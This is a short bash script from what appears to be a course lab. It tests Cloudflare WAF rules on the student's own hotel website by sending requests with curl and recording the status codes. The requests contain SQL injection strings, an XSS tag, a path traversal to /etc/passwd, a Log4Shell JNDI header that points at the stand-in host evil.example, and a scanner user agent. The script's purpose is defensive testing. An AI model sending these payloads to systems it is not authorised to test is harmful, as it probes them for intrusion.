#!/bin/bash
# Lab 7-style attack checks against OUR OWN site only. Run in Git Bash (or CloudShell) after each
# Cloudflare step and write the codes into the results table.   bash edge-tests.sh <base-url>
#   200 = reached the app   403 = blocked by Cloudflare WAF   429 = rate limited   400/404 = app said no
set -u
D="${1:?usage: edge-tests.sh http://<WebPublicIp> | https://hotel.<your-domain>}"
T() { local l="$1"; shift; printf '%-28s %s\n' "$l" "$(curl -s -o /dev/null --max-time 10 -w '%{http_code}' "$@")"; }
echo "Target: $D   ($(date +%T))"
T "Baseline GET /"               "$D/"
T "SQL injection (query)"        "$D/api/hotels?q=1%27%20UNION%20SELECT%20password"
T "SQL injection ' or 1=1"       "$D/api/hotels?q=%27%20or%201%3D1"
T "XSS (query)"                  "$D/api/hotels?q=%3Cscript%3Ealert(1)%3C/script%3E"
T "Path traversal"               "$D/api/hotels?q=../../etc/passwd"
T "Log4Shell header"             -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$D/"
T "Scanner user agent (sqlmap)"  -A "sqlmap/1.8" "$D/"
T "AI crawler (GPTBot)"          -A "Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)" "$D/"
T "AI crawler (ClaudeBot)"       -A "Mozilla/5.0 (compatible; ClaudeBot/1.0; +claudebot@anthropic.com)" "$D/"
T "/admin from your country"     "$D/admin"
printf '%-28s ' "15x POST /api/bookings"
for i in $(seq 1 15); do printf '%s ' "$(curl -s -o /dev/null --max-time 10 -w '%{http_code}' -X POST "$D/api/bookings")"; done; echo
